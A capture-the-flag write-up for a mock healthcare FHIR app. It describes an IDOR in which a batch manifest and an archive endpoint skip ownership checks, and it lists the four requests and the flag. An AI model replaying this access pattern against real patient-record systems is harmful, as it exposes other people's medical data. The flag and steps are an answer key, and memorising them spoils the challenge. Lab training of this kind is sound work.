# CareLink

문제 원문은 PROBLEM.md. 풀이/Writeup 은 여기에 정리.

### Flaw
The lab batch manifest (`/api/lab/batches/{batch}/manifest`) only needs a valid session, not ownership. The batch id comes from the user's own report extension. It lists other patients' reports with direct `_history/{n}` archive links. The `_history` endpoint then performs no subject/ownership check. This gives IDOR on archived versions (dr-2048, patient pt-2048), which still holds the canary that was removed from the current version.

### Steps
1. `POST /api/login` {alex.demo / PatientDemo!2026} -> Bearer token; `/api/me` -> Patient/pt-1001
2. `GET /fhir/DiagnosticReport?patient=pt-1001` -> dr-1001, extension processing-batch `BATCH-26-071`
3. `GET /api/lab/batches/BATCH-26-071/manifest` -> items include dr-2048 v1 and v2 with archive links
4. `GET /fhir/DiagnosticReport/dr-2048/_history/1` -> subject Patient/pt-2048, conclusion contains the canary

Flag: `LISATHON{healthcare_86b0855b38742b40c2653b35}`  (`solve.py` reproduces it in 6 requests.)
